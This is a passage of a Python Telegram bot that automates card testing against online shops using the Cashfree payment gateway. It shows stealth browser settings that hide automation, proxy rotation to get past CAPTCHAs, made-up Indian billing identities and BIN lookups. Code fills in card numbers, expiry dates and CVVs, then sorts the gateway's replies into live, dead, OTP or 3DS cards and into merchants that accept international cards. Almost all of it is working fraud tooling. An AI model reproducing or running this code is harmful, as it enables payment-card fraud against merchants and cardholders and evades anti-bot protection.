        if d8 in BIN_CACHE:
            return BIN_CACHE[d8]
        r = requests.get("https://lookup.binlist.net/", params={"number": d8},
                         headers={"User-Agent": "Mozilla/5.0"}, timeout=10)
        if r.status_code == 200:
            c = (r.json().get("country") or {}).get("alpha2", "") or "IN"
            BIN_CACHE[d8] = c
            return c
    except Exception:
        pass
    return "IN"

FIRST_N = ["Aarav", "Vivaan", "Aditya", "Rohan", "Kabir", "Arjun", "Ishaan",
           "Rahul", "Siddharth", "Nikhil"]
LAST_N  = ["Sharma", "Verma", "Singh", "Gupta", "Patel", "Khan", "Reddy",
           "Nair", "Iyer", "Joshi"]
STREETS = ["Residency Road", "Park Street", "Station Road", "Lake View Road",
           "Gandhi Nagar", "Market Road"]

ADDR_T = {
    "IN": {"city": "Mumbai", "state": "Maharashtra", "zip": "400001",
           "country": "India", "phone": "+91 98", "pd": 8},
    "US": {"city": "New York", "state": "New York", "zip": "10001",
           "country": "United States", "phone": "+1 212", "pd": 7},
    "GB": {"city": "London", "state": "England", "zip": "SW1A 1AA",
           "country": "United Kingdom", "phone": "+44 20", "pd": 8},
    "AE": {"city": "Dubai", "state": "Dubai", "zip": "00001",
           "country": "United Arab Emirates", "phone": "+971 4", "pd": 7},
    "CA": {"city": "Toronto", "state": "Ontario", "zip": "M5V 2T6",
           "country": "Canada", "phone": "+1 416", "pd": 7},
    "AU": {"city": "Sydney", "state": "NSW", "zip": "2000",
           "country": "Australia", "phone": "+61 2", "pd": 8},
    "SG": {"city": "Singapore", "state": "Central", "zip": "018956",
           "country": "Singapore", "phone": "+65 6", "pd": 7},
    "SA": {"city": "Riyadh", "state": "Riyadh", "zip": "12211",
           "country": "Saudi Arabia", "phone": "+966 11", "pd": 7},
    "DE": {"city": "Berlin", "state": "Berlin", "zip": "10115",
           "country": "Germany", "phone": "+49 30", "pd": 7},
    "FR": {"city": "Paris", "state": "Paris", "zip": "75001",
           "country": "France", "phone": "+33 1", "pd": 8},
}

IN_CITIES = [
    ("Mumbai", "Maharashtra", "400001"),
    ("Delhi", "Delhi", "110001"),
    ("Bengaluru", "Karnataka", "560001"),
    ("Hyderabad", "Telangana", "500001"),
    ("Chennai", "Tamil Nadu", "600001"),
    ("Kolkata", "West Bengal", "700001"),
    ("Pune", "Maharashtra", "411001"),
    ("Jaipur", "Rajasthan", "302001"),
    ("Lucknow", "Uttar Pradesh", "226001"),
    ("Ahmedabad", "Gujarat", "380001"),
    ("Chandigarh", "Chandigarh", "160001"),
    ("Kochi", "Kerala", "682001"),
    ("Bhopal", "Madhya Pradesh", "462001"),
    ("Indore", "Madhya Pradesh", "452001"),
    ("Nagpur", "Maharashtra", "440001"),
    ("Visakhapatnam", "Andhra Pradesh", "530001"),
    ("Patna", "Bihar", "800001"),
    ("Surat", "Gujarat", "395001"),
    ("Ludhiana", "Punjab", "141001"),
    ("Noida", "Uttar Pradesh", "201301"),
    ("Gurugram", "Haryana", "122001"),
    ("Navi Mumbai", "Maharashtra", "400705"),
]

def gen_profile(card):
    """HAR CALL pe random INDIA billing profile (same card = alag profile).
    Sirf India — koi aur country nahi."""
    first = random.choice(FIRST_N)
    last = random.choice(LAST_N)
    name = (card.get("name") or "").strip()
    if name and name.upper() != "CARD HOLDER":
        first = name.upper().split()[0]  # real card = card ka first name
    city, state, zipc = random.choice(IN_CITIES)
    street = random.choice(STREETS)
    house = random.randint(5, 250)
    phone = f"+91 {random.randint(90000, 99999)} {random.randint(10000, 99999)}"
    r4 = random.randint(1000, 9999)
    return {"email": f"{first.lower()}.{last.lower()}{r4}@gmail.com",
            "phone": phone,
            "first": first, "last": last,
            "address1": f"{house} {street}",
            "city": city, "state": state, "zip": zipc,
            "country": "India", "country_code": "IN"}

STEALTH_JS = """
Object.defineProperty(navigator,'webdriver',{get:()=>undefined});
window.chrome={runtime:{},loadTimes:()=>{},csi:()=>{}};
Object.defineProperty(navigator,'languages',{get:()=>['en-US','en']});
Object.defineProperty(navigator,'plugins',{get:()=>[1,2,3,4,5]});
"""

async def launch_ctx(pw, proxy=None):
    """Stealth browser launch. BROWSER env: chromium (default) ya webkit.
    HEADLESS=0 + DISPLAY set = VNC wala browser."""
    headless = os.environ.get("HEADLESS", "1") != "0"
    if not headless and not os.environ.get("DISPLAY"):
        headless = True
    engine = os.environ.get("BROWSER", "chromium").lower()
    if engine == "webkit":
        browser = await pw.webkit.launch(headless=headless)
        ctx_kwargs = dict(viewport={"width": 1366, "height": 950},
                          user_agent=("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                                      "AppleWebKit/605.1.15 (KHTML, like Gecko) "
                                      "Version/17.4 Safari/605.1.15"),
                          locale="en-US", timezone_id="Asia/Kolkata")
    else:
        browser = await pw.chromium.launch(
            headless=headless,
            args=["--disable-blink-features=AutomationControlled",
                  "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-features=IsolateOrigins,site-per-process"])
        ctx_kwargs = dict(viewport={"width": 1366, "height": 950},
                          user_agent=UA, locale="en-US",
                          timezone_id="Asia/Kolkata")
    if proxy:
        px = parse_proxy(proxy)
        if px:
            ctx_kwargs["proxy"] = px
    ctx = await browser.new_context(**ctx_kwargs)
    await ctx.add_init_script(STEALTH_JS)
    return browser, ctx

# ─── helpers: JS-setter (garble-proof) + gateway text capture ───
JS_SET_VALUE = '''(args) => {
    const inps = Array.from(document.querySelectorAll('input, select, textarea'));
    let inp = null;
    if (args.name) {
        inp = inps.find(i => (i.name === args.name || i.id === args.name)
                            && i.offsetParent !== null);
    }
    if (!inp && args.pat) {
        const re = new RegExp(args.pat, 'i');
        inp = inps.find(i => {
            const aria = (i.getAttribute && i.getAttribute('aria-label')) || '';
            return [i.name, i.id, i.placeholder, aria]
                .some(a => a && re.test(a)) && i.offsetParent !== null;
        });
    }
    if (!inp) return 'no-input';
    inp.focus();
    const proto = inp.tagName === 'TEXTAREA' ? window.HTMLTextAreaElement.prototype
                 : inp.tagName === 'SELECT' ? window.HTMLSelectElement.prototype
                 : window.HTMLInputElement.prototype;
    const desc = Object.getOwnPropertyDescriptor(proto, 'value');
    if (desc && desc.set) desc.set.call(inp, args.v);
    else inp.value = args.v;
    inp.dispatchEvent(new Event('input', {bubbles: true}));
    inp.dispatchEvent(new Event('change', {bubbles: true}));
    inp.dispatchEvent(new Event('blur', {bubbles: true}));
    return String(inp.value);
}'''

async def js_set_anyframe(page, value, name=None, pat=None):
    """JS native-setter se value set karo (mask-safe, garble-proof).
    Sab frames try. Returns set-value ya 'no-input'."""
    for fr in frames_of(page):
        try:
            r = await fr.evaluate(JS_SET_VALUE,
                                  {"name": name or "", "pat": pat or "", "v": value})
        except Exception:
            continue
        if r and r != 'no-input':
            return r
    return 'no-input'

def norm_eq(a, b):
    return (a or '').replace(' ', '').lower() == (b or '').replace(' ', '').lower()

async def all_page_text(ctx):
    """Saare pages + saare frames ka text (gateway response kabhi bhi ho)."""
    parts = []
    try:
        pgs = list(ctx.pages)
    except Exception:
        pgs = []
    for pg in pgs:
        for fr in pg.frames:
            try:
                t = await fr.evaluate('() => document.body ? document.body.innerText : ""')
                if t:
                    parts.append(t)
            except Exception:
                pass
    return "\n".join(parts)

def classify_response(low):
    """Gateway response classify.
    NOTE: 3DS text se NAHI — sirf URL redirect se (Cashfree page pe
    'Net Banking' jaise static options false-positive nahi karein)."""
    for kw in SUCCESS:
        if kw in low: return "PURCHASED", kw
    for kw in OTP:
        if kw in low: return "INTL_ON_OTP", kw
    for kw in CAPTCHA:
        if kw in low: return "CAPTCHA", kw
    for kw in DECLINE:
        if kw in low: return "DECLINED", kw
    return None, None

async def card_test(item, proxy=None, card=None, hard_timeout=420):
    """Watchdog wrapper: poora test max `hard_timeout` (default 7 min) mein.
    Timeout hone pe partial result + screenshot — kabhi hang nahi."""
    try:
        return await asyncio.wait_for(
            _card_test_inner(item, proxy, card), timeout=hard_timeout)
    except asyncio.TimeoutError:
        tlog(f"WATCHDOG: {hard_timeout}s limit hit — aborting")
        save_result({"host": item.get("host", "?"), "status": "TIMEOUT",
                     "signal": "watchdog", "submitted": False})
        return {"status": "NO_RESULT", "signal": "watchdog-timeout",
                "shot": None, "url_final": None,
                "note": f"{hard_timeout}s ke andar complete nahi hua (site slow/block) — dobara try karo"}
    except Exception as e:
        return {"status": "ERR", "signal": str(e)[:100], "shot": None,
                "url_final": None, "note": "unexpected error"}


async def _card_test_inner(item, proxy=None, card=None):
    """
    PRODUCTION CARD TEST — every step live-proven:
      product(cheapest) → size → cart(1 qty) → checkout → random-INDIA address
      → shipping method → CASHFREE select (real click) → Pay now (redirect)
      → Card tab → JS-setter type (garble-proof) → Proceed to Pay → monitor.
    response = classify (insufficient/unsupported/decline/OTP/3DS/invalid-offer),
    + final screen text Agar clear na ho. Everything screenshot + note ke saath.
    """
    card = card or load_card()
    if not card_set(card):
        return {"status": "ERR", "signal": "card_not_set",
                "shot": None, "url_final": None,
                "note": "Pehle /card ya /cardd se card set karo"}
    num = card["number"].replace(" ", "")
    exp = card["expiry"].replace(" ", "")
    cvv = card["cvv"].strip()
    name = card["name"].strip()

    res = {"status": "NO_RESULT", "signal": "", "shot": None,
           "url_final": None, "note": ""}
    ctx = None
    page = None
    try:
        async with async_playwright() as pw:
            browser, ctx = await launch_ctx(pw, proxy)
            page = await ctx.new_page()
            page.set_default_timeout(25000)

            # ────────────────── A. CART (fresh retry up to 3x) ──────────────────
            start = item.get("product_url") or item["url"]
            tlog(f"A. CART start: {start[:60]}")
            carted = False
            for att in (0, 1, 2):
                try:
                    await page.goto(start, wait_until="domcontentloaded", timeout=60000)
                except Exception as e:
                    res["note"] = f"Product page open fail: {str(e)[:60]}"
                    if att == 2:
                        res.update(status="NO_RESULT", url_final=page.url)
                        snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_noproduct.png"
                        try: await page.screenshot(path=snap); res["shot"] = snap
                        except Exception: pass
                        await page.context.close(); await browser.close()
                        return res
                    await page.wait_for_timeout(5000); continue
                await page.wait_for_timeout(2500)
                if not item.get("product_url"):
                    for sel in ["a[href*='/products/']", "a[href*='/product/']"]:
                        try:
                            loc = page.locator(sel)
                            if await loc.count():
                                await loc.first.click(timeout=3000)
                                break
                        except Exception:
                            continue
                    await page.wait_for_timeout(2000)
                await pick_size(page)
                await atc_robust(page)
                await page.wait_for_timeout(4500)
                carted = await cart_verify(page)
                if carted is None:
                    # verify nahi ho paya (fetch timeout) — page text se guess karo
                    btxt = await safe_eval(page, '() => document.body ? document.body.innerText.toLowerCase() : ""', timeout=10) or ""
                    carted = any(k in btxt for k in ("added to cart", "proceed to checkout",
                                                    "in your cart", "1 item"))
                    tlog(f"A. cart verify=unknown -> text-guess {carted}")
                if carted:
                    break
                tlog(f"A. cart attempt {att+1} failed — retry")
            if not carted:
                res.update(status="NO_RESULT", url_final=page.url,
                           note="Cart mein item add nahi hua (3 try bhi)")
                snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_nocart.png"
                try: await page.screenshot(path=snap); res["shot"] = snap
                except Exception: pass
                await page.context.close(); await browser.close()
                return res

            # ────────────────── B. CHECKOUT ──────────────────
            tlog("A. cart OK -> B. CHECKOUT")
            if not await goto_checkout(page, start):
                res.update(status="NO_RESULT", url_final=page.url,
                           note="Checkout page tak nahi pahuncha")
                snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_nocheckout.png"
                try: await page.screenshot(path=snap); res["shot"] = snap
                except Exception: pass
                await page.context.close(); await browser.close()
                return res
            await page.wait_for_timeout(2000)

            # ────────────────── C. SHIP + RANDOM INDIA ADDRESS ──────────────────
            tlog("B. checkout OK -> C. ADDRESS")
            profile = gen_profile(card)
            tlog("C1. profile ready")
            # Ship select (PICK_UP default ho toh SHIP kar do — sirf click karo)
            try:
                await safe_eval(page, '''() => {
                    const t = Array.from(document.querySelectorAll('label,button')).find(
                        e => e.textContent && e.textContent.trim() === 'Ship' && e.offsetParent !== null);
                    if (t) t.click();
                }''')
                await page.wait_for_timeout(2000)
            except Exception:
                pass

            tlog("C2. Ship clicked")
            # JS-setter fill (garble-proof — React friendly)
            VALS = {"email": profile["email"], "firstName": profile["first"],
                    "lastName": profile["last"], "address1": profile["address1"],
                    "city": profile["city"], "postalCode": profile["zip"],
                    "phone": profile["phone"].replace(" ", "")}
            await safe_eval(page, '''(fields) => {
                for (const [k, v] of Object.entries(fields)) {
                    const inp = document.querySelector(`input[name="${k}"]`);
                    if (!inp) continue;
                    inp.focus();
                    const setter = Object.getOwnPropertyDescriptor(
                        window.HTMLInputElement.prototype, 'value').set;
                    setter.call(inp, v);
                    inp.dispatchEvent(new Event('input', {bubbles: true}));
                    inp.dispatchEvent(new Event('change', {bubbles: true}));
                    inp.blur();
                }
            }''', VALS)
            tlog("C3. fields filled")
            # province/state select
            try:
                await safe_eval(page, '''(st) => {
                    const sels = Array.from(document.querySelectorAll('select'));
                    for (const s of sels) {
                        const opt = Array.from(s.options).find(
                            o => o.label && o.label.trim().toLowerCase() === st.trim().toLowerCase());
                        if (opt) {
                            s.value = opt.value;
                            s.dispatchEvent(new Event('change', {bubbles: true}));
                            return true;
                        }
                    }
                    return false;
                }''', profile["state"])
            except Exception:
                pass
            await page.wait_for_timeout(2000)

            tlog("C4. state selected")
            # Submit (contact form) — dobara MAYBE koi dusra Submit overlap ho
            try:
                await safe_eval(page, '''() => {
                    const all = Array.from(document.querySelectorAll(
                        'button:not([aria-hidden=true]), input[type=submit]:not([aria-hidden=true])'))
                        .filter(x => x.offsetParent !== null);
                    const t = all.reverse().find(x =>
                        (x.textContent || x.value || '').trim() === 'Submit');
                    if (t) t.click();
                }''')
            except Exception:
                pass
            await page.wait_for_timeout(9000)

            # ────────────────── D. SHIPPING METHOD (Standard/sasta) ──────────────────
            tlog("C. address submitted -> D. SHIPPING METHOD")
            try:
                await safe_eval(page, '''() => {
                    let found = null;
                    // dobara dhoondho shadow DOM se bhi
                    function walk(root) {
                        for (const n of root.querySelectorAll('*')) {
                            if (n.shadowRoot) walk(n.shadowRoot);
                            const x = (n.textContent || '').trim();
                            if ((/^standard/i.test(x) || /^free/i.test(x)) && x.length < 50
                                && n.children.length <= 2)
                                found = n;
                        }
                    }
                    walk(document);
                    if (found) {
                        const t = found.closest('label,button,[role=button]') || found;
                        t.scrollIntoView({block: 'center'});
                        t.click();
                    }
                }''')
                await page.wait_for_timeout(2500)
            except Exception:
                pass

            # ────────────────── E. CASHFREE OPTION — select + VERIFY (must be true) ──────────────────
            tlog("D. shipping done -> E. CASHFREE SELECT")
            cf_ok = False
            for _try in range(4):
                cf_state = await safe_eval(page, '''() => {
                    // pehle: already selected?
                    const labels = Array.from(document.querySelectorAll('label[data-option-selected]'));
                    const cf = labels.find(l => /^Cashfree/i.test((l.textContent || '').trim()));
                    if (cf && cf.getAttribute('data-option-selected') === 'true')
                        return 'already';
                    if (cf) {
                        cf.scrollIntoView({block: 'center'});
                        cf.click();
                        return 'clicked';
                    }
                    // fallback: koi bhi element jiska text Cashfree se shuru ho
                    const all = Array.from(document.querySelectorAll('label,li,div,button'));
                    let best = null;
                    for (const n of all) {
                        const t = (n.textContent || '').trim();
                        if (/^Cashfree/i.test(t) && t.length < 90 && n.children.length < 4)
                            best = n;
                    }
                    if (best) {
                        (best.closest('label') || best).click();
                        return 'clicked-fallback';
                    }
                    return null;
                }''')
                if not cf_state:
                    break
                await page.wait_for_timeout(2500)
                # verify state
                cf_ok = await safe_eval(page, '''() => {
                    const l = Array.from(document.querySelectorAll('label[data-option-selected]'))
                        .find(x => /^Cashfree/i.test((x.textContent || '').trim()));
                    return l ? l.getAttribute('data-option-selected') === 'true' : false;
                }''')
                if cf_ok:
                    break
            if not cf_ok:
                res.update(status="NO_CF_OPTION", url_final=page.url,
                           note="Cashfree option select nahi hua (dusra gateway default rahega) — test skip")
                snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_nocf.png"
                try: await page.screenshot(path=snap); res["shot"] = snap
                except Exception: pass
                await page.context.close(); await browser.close()
                return res

            # ────────────────── F. PAY NOW → Cashfree redirect ──────────────────
            tlog(f"E. cashfree selected -> F. PAY NOW")
            try:
                await safe_eval(page, '''() => {
                    const all = Array.from(document.querySelectorAll(
                        'button:not([aria-hidden=true])')).filter(x => x.offsetParent !== null);
                    const t = all.reverse().find(x => /^pay/i.test((x.textContent || '').trim())
                        || x.id === 'continueButton');
                    if (t) t.click();
                }''')
            except Exception:
                pass

            # redirect wait — Cashfree page ya frame, max 90s
            cf = None
            for _ in range(45):
                await asyncio.sleep(2)
                for pg in ctx.pages:
                    if "cashfree" in pg.url.lower():
                        cf = pg; break
                    for fr in pg.frames:
                        if "cashfree" in fr.url.lower():
                            cf = pg; break
                    if cf: break
                if cf: break
            if cf is None:
                body = ""
                try: body = await page.inner_text("body", timeout=8000)
                except Exception: pass
                st, kw = classify(body.lower())
                res.update(status=st or "NO_RESULT", signal=kw or "",
                           url_final=page.url,
                           note=body[:300].replace("\n", " ").strip() or "kahi ruk gaya — screenshot dekho")
                snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_noredirect.png"
                try: await page.screenshot(path=snap); res["shot"] = snap
                except Exception: pass
                await page.context.close(); await browser.close()
                return res
            if cf is not page:
                page = cf
            await page.wait_for_timeout(8000)

            # ────────────────── G. (best-effort) currency fix INR ──────────────────
            tlog(f"F. redirect -> {page.url[:70]}")
            try:
                btxt = await safe_eval(page, '() => document.body ? document.body.innerText : ""')
                if "Current Currency" in btxt and "USD" in btxt:
                    await safe_eval(page, '''() => {
                        const els = Array.from(document.querySelectorAll('a,button,span')).filter(
                            e => e.offsetParent !== null && /change currency/i.test((e.textContent || '').trim()));
                        if (els.length) els[0].click();
                    }''')
                    await page.wait_for_timeout(2000)
                    await safe_eval(page, '''() => {
                        const els = Array.from(document.querySelectorAll('a,button,span,li')).filter(
                            e => e.offsetParent !== null && (e.textContent || '').trim() === 'INR');
                        if (els.length) els[0].click();
                    }''')
                    await page.wait_for_timeout(2000)
            except Exception:
                pass

            # ────────────────── H. CARD TAB ──────────────────
            tlog("G. on cashfree page -> H. CARD TAB")
            try:
                await safe_eval(page, '''() => {
                    const t = Array.from(document.querySelectorAll('div,span,button,label,li')).find(
                        e => (e.textContent || '').trim() === 'Card' && e.offsetParent !== null
                        && e.children.length < 3);
                    if (t) { t.scrollIntoView({block: 'center'}); t.click(); }
                }''')
            except Exception:
                pass
            await page.wait_for_timeout(6000)

            # ────────────────── I. CARD FIELDS — exact-name + regex fallback, JS-setter ──────────────────
            tlog("H. card tab clicked -> I. CARD FIELDS")
            CARDSPEC = [
                ("number", num, [
                    ("input[name='cardNumber']", num),
                    ("input[name='card_number']", num),
                    ("input[placeholder*='Card'], input[name*='number']", num),
                    ("input[type='text'], input[type='tel']", num, True)]),
                ("expiry", exp, [
                    ("input[name='validThrough']", exp),
                    ("input[name='expiry']", exp),
                    ("input[placeholder*='MM'], input[name*='expir']", exp)]),
                ("cvv", cvv, [
                    ("input[name='cvv']", cvv),
                    ("input[name='cvn'], input[type='password']", cvv)]),
                ("name", name, [
                    ("input[name='cardHolderName']", name),
                    ("input[name='name'], input[name*='holder']", name)]),
            ]
            ok_num = False
            for key, val, sels in CARDSPEC:
                done = False
                for sel, sval, *wide in sels:
                    try:
                        r = await safe_eval(page, '''(args) => {
                            // exact selector first
                            let inp = args.sel ? document.querySelector(args.sel) : null;
                            if (!inp && args.pat) {
                                const re = new RegExp(args.pat, 'i');
                                const inps = Array.from(document.querySelectorAll('input[type=text],input[type=tel],input[type=password]'));
                                for (const i of inps) {
                                    if (re.test((i.id||i.name||i.placeholder||'').toLowerCase()) && i.offsetParent !== null) { inp = i; break; }
                                }
                            }
                            if (!inp) return 'no-input';
                            inp.focus();
                            const proto = inp.tagName === 'TEXTAREA' ? window.HTMLTextAreaElement.prototype
                                         : window.HTMLInputElement.prototype;
                            Object.getOwnPropertyDescriptor(proto, 'value').set.call(inp, args.v);
                            inp.dispatchEvent(new Event('input', {bubbles: true}));
                            inp.dispatchEvent(new Event('change', {bubbles: true}));
                            inp.dispatchEvent(new Event('blur', {bubbles: true}));
                            return String(inp.value);
                        }''', {"sel": sel, "v": sval, "pat": None})
                        if r and r != 'no-input':
                            if key == 'number' and r.replace(' ', '') == num:
                                ok_num = True
                            done = True
                            break
                    except Exception:
                        continue
                if key == 'number' and not ok_num:
                    res.update(status="NO_CARD_FORM", url_final=page.url,
                               note="Cashfree card form nahi mila ya card number set nahi hua")
                    snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_nocf2.png"
                    try: await page.screenshot(path=snap); res["shot"] = snap
                    except Exception: pass
                    await page.context.close(); await browser.close()
                    return res
            snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_card.png"
            try: await page.screenshot(path=snap); res["shot"] = snap
            except Exception: pass

            # ────────────────── J. applied offer hatao (best-effort) ──────────────────
            tlog("I. card filled -> K. PAY CLICK")
            try:
                await safe_eval(page, '''() => {
                    const all = Array.from(document.querySelectorAll(
                        'button:not([aria-hidden=true]), a')).filter(x => x.offsetParent !== null);
                    const t = all.reverse().find(x => /proceed to pay|^pay\\b/i.test(
                        (x.textContent || '').trim()));
                    if (t) t.click();
                }''')
            except Exception:
                pass

            # ────────────────── L. GATEWAY RESPONSE — monitor (150s) ──────────────────
            tlog("K. pay clicked -> L. MONITOR 150s")
            result = None
            t0 = time.time()
            last_urls = {id(pg): pg.url for pg in ctx.pages}
            merchant_host = item["host"]
            WRONG_GW = ("snapmint", "razorpay", "payu", "instamojo", "cashfree" + "-no")
            while time.time() - t0 < 150:
                # ── GATEWAY GUARD: agar Cashfree ke bajaye koi aur gateway khula,
                #    toh uske OTP/decline ko INTL verdict mat samjho ──
                wrong_gw = None
                on_cashfree = False
                for pg in ctx.pages:
                    try: u = pg.url.lower()
                    except Exception: continue
                    if "cashfree.com" in u:
                        on_cashfree = True
                    elif any(g in u for g in ("snapmint", "razorpay", "payu.in",
                                              "instamojo", "paytm", "phonepe")):
                        wrong_gw = u
                if wrong_gw and not on_cashfree:
                    result = ("WRONG_GATEWAY", "gateway=" + wrong_gw[:60], "")
                    break

                body = ""
                for pg in ctx.pages:
                    try: body += (await pg.inner_text("body", timeout=3000)).lower() + "\n"
                    except Exception: pass
                    for fr in pg.frames:
                        try: body += (await fr.evaluate("() => document.body ? document.body.innerText : ''")).lower() + "\n"
                        except Exception: continue
                low = body
                st, kw = classify(low)
                # Cashfree pe nahi hain toh OTP/decline verdict nahi maanenge
                if st and not on_cashfree:
                    st, kw = None, None
                if st:
                    result = (st, kw, low); break
                # 3DS = redirect to external bank domain (sirf Cashfree se)
                for pg in ctx.pages:
                    try: u = pg.url
                    except Exception: continue
                    if u != last_urls.get(id(pg), u):
                        last_urls[id(pg)] = u
                        h = u.lower()
                        if on_cashfree and (re.search(r"(?i)3ds|secure|netbanking", h)
                                or ("bank" in h and "cashfree" not in h)):
                            result = ("INTL_ON_3DS", "url-redirect: " + u[:80], low); break
                if result: break
                await page.wait_for_timeout(2500)
            snap = f"{SHOT_DIR}/{datetime.now():%H%M%S}_final.png"
            try: await page.screenshot(path=snap); res["shot"] = snap
            except Exception: pass
            res["url_final"] = page.url
            if result:
                st, kw, body = result
                res["status"] = st
                res["signal"] = kw
                i = body.find(kw)
                res["note"] = body[max(0, i - 100): i + 220].replace("\\n", " ").strip()
            else:
                res["status"] = "NO_RESULT"
                res["note"] = "150s mein clear gateway signal nahi — screenshot dekho"
            await browser.close()
    except Exception as e:
        res.update(status="ERR", signal=str(e)[:120], note="browser crash/timeout")
        try:
            if page:
                shot = f"{SHOT_DIR}/{datetime.now():%H%M%S}_err.png"
                await page.screenshot(path=shot); res["shot"] = shot
                await page.context.close()
        except Exception:
            pass
    return res

# ─────────── probe verdict (dummy card se INTL ON/OFF) ───────────
def probe_verdict(res):
    """Dummy card ke response se INTL ON / OFF / MAYBE / DEAD decide karo."""
    st = res["status"]
    if st in ("INTL_ON_OTP", "INTL_ON_3DS", "PURCHASED"):
        return "ON"
    if st == "DECLINED":
        note = (res.get("note", "") + " " + res.get("signal", "")).lower()
        # card khud invalid/expired = card DEAD (agla card try), verdict unknown
        dead_kw = ["invalid card", "card is invalid", "expired card",
                   "card not recognized", "card has expired", "card expired",
                   "card no longer valid", "is expired"]
        if any(k in note for k in dead_kw):
            return "DEAD"
        # card number/brand reject = gateway OFF; paisa nahi = ON
        off_kw = ["unsupported", "not supported", "card type", "not accepted",
                  "card not accepted", "try another card", "use a different card",
                  "contact your bank", "declined by", "declined by bank",
                  "bank declined"]
        on_kw = ["insufficient", "do not have enough", "not enough funds",
                 "no funds", "funds not"]
        if any(k in note for k in off_kw):
            return "OFF"
        if any(k in note for k in on_kw):
            return "ON"
        return "MAYBE"
    if st in ("CAPTCHA", "NO_CARD_FORM", "NO_RESULT", "ERR",
              "NO_CF_OPTION", "WRONG_GATEWAY", "NO_CART", "NO_CHECKOUT"):
        return "UNKNOWN"
    return "UNKNOWN"

async def run_probe(chat_id, bot, item, proxy=None):
    """Dummy card se ek site probe karo (dead card pe auto-rotate)."""
    if not pick_dcard():
        await bot.send_message(chat_id, "⚠️ Koi live dummy card nahi.\n"
                                         "/cardd se ek add karo (ya dead ko reset karo).")
        return None
    proxy = proxy or pick_proxy()
    res, v = None, "UNKNOWN"
    for _attempt in range(3):  # max 3 dummy cards tak rotate
        card = pick_dcard()
        if not card:
            res, v = {"status": "ERR", "note": "pool khatam", "signal": ""}, "UNKNOWN"
            break
        await bot.send_message(chat_id,
            f"🔎 PROBE: {item['host']}  (card ****{card['number'][-4:]}, "
            f"proxy {proxy or 'direct'})")
        res = await card_test(item, proxy, card=card)
        v = probe_verdict(res)
        if v == "DEAD":
            mark_dcard(card["number"], dead=True)
            await bot.send_message(chat_id,
                f"⚠️ Card ****{card['number'][-4:]} bank-ne reject (invalid/expired) — "
                f"DEAD mark. Agla card try...")
            continue
        break
    # update queue
    q = load_queue()
    for it in q:
        if it["host"] == item["host"]:
            it["probe"] = v
            it["probe_date"] = datetime.now().strftime("%Y-%m-%d")
            it["probe_note"] = (res.get("note", "") if res else "")[:150]
            it["probe_signal"] = (res.get("signal", "") if res else "")
    save_queue(q)
    mark = {"ON": "✅✅ ON", "OFF": "❌ OFF", "MAYBE": "🤔 MAYBE (real card se confirm)",
            "UNKNOWN": "❓ UNKNOWN (captcha/error — baad mein phir)",
            "DEAD": "💀 CARD DEAD"}.get(v, "❓")
    txt = (f"◆ PROBE RESULT: {item['host']}\n{mark}\n"
           f"Signal: {(res or {}).get('signal', '')}\n"
           f"Note: {(res or {}).get('note', '')[:160]}")
    shot = (res or {}).get("shot")
    if shot and os.path.exists(shot):
        with open(shot, "rb") as ph:
            await bot.send_photo(chat_id, ph, caption=txt[:1000])
    else:
        await bot.send_message(chat_id, txt)
    return v

async def do_test_flow(chat_id, bot, item, msg_id=None, card=None, label="TEST"):
    """One full test with CAPTCHA retry (different proxy). card=None → real card."""
    n = submissions_today()
    if n >= DAILY_CAP:
        await bot.send_message(chat_id,
            f"🔒 Aaj ka cap poora ({n}/{DAILY_CAP}). Kal phir. /lock se band rakho.")
        return
    if locked():
        await bot.send_message(chat_id, "🔒 Bot locked hai. /lock se kholo.")
        return
    proxy = pick_proxy()
    cinfo = mask_card(card or load_card())
    await bot.send_message(chat_id,
        f"▶ {label}: {item['host']}\nproxy: {proxy or 'direct'}\n"
        f"Card: {cinfo}\n\n⏳ site → product → cart → checkout "
        f"→ card entry → Pay...\n(2-4 min lagega)")
    for attempt in (1, 2):
        res = await card_test(item, proxy, card=card)
        if res["status"] == "CAPTCHA" and attempt == 1:
            proxy2 = pick_proxy(avoid=proxy)
            await bot.send_message(chat_id,
                f"🤖 CAPTCHA pakda. Proxy badal ke retry "
                f"({proxy2 or 'direct'})...")
            proxy = proxy2
            continue
        break
    # update queue
    q = load_queue()
    for it in q:
        if it["host"] == item["host"]:
            it["tested"] = res["status"]
            it["tested_date"] = datetime.now().strftime("%Y-%m-%d")
            it["test_note"] = res.get("note", "")[:150]
            it["test_signal"] = res.get("signal", "")
    save_queue(q)
    save_result({"host": item["host"], "status": res["status"],
                 "signal": res.get("signal", ""), "proxy": (proxy or "direct")[-12:],
                 "submitted": res["status"] not in ("NO_CARD_FORM", "NO_RESULT", "ERR"),
                 "price": (item.get("cheapest") or [None])[0]})
    await send_result(bot, chat_id, item, res)

async def send_result(bot, chat_id, item, res):
    st = res["status"]
    emoji = {"INTL_ON_OTP": "✅✅", "INTL_ON_3DS": "✅✅", "DECLINED": "❌",
             "PURCHASED": "🏆⚠️", "CAPTCHA": "🤖", "NO_RESULT": "❓",
             "NO_CARD_FORM": "📝", "ERR": "💥", "WRONG_GATEWAY": "🚫",
             "NO_CF_OPTION": "🚫", "NO_CART": "🛒", "NO_CHECKOUT": "🧾"}.get(st, "❓")
    txt = f"{emoji} {st}\n"
    if st == "INTL_ON_OTP":
        txt += (f"INTERNATIONAL ACCEPTED (OTP aaya — bot ne STOP kar diya).\n"
                f"Signal: {res.get('signal','')}\n🎯 Yehi answer tha. OTP nahi type hua "
                f"(type karna = real purchase).")
    elif st == "INTL_ON_3DS":
        txt += f"INTERNATIONAL ACCEPTED (bank/3DS redirect).\nURL: {res.get('url_final','')[:90]}"
    elif st == "DECLINED":
        txt += f"DECLINED → international OFF ya card reject.\nSite bola: {res.get('note','')[:160]}"
    elif st == "PURCHASED":
        txt += ("⚠️⚠️ REAL PURCHASE — paisa katega, item buy ho chuka hai!\n"
                f"Order ref: {res.get('note','')[:160]}")
    elif st == "CAPTCHA":
        txt += "Bot detect ho gaya (2 proxy bhi try ho chuke). Manual try ya baad mein."
    elif st == "WRONG_GATEWAY":
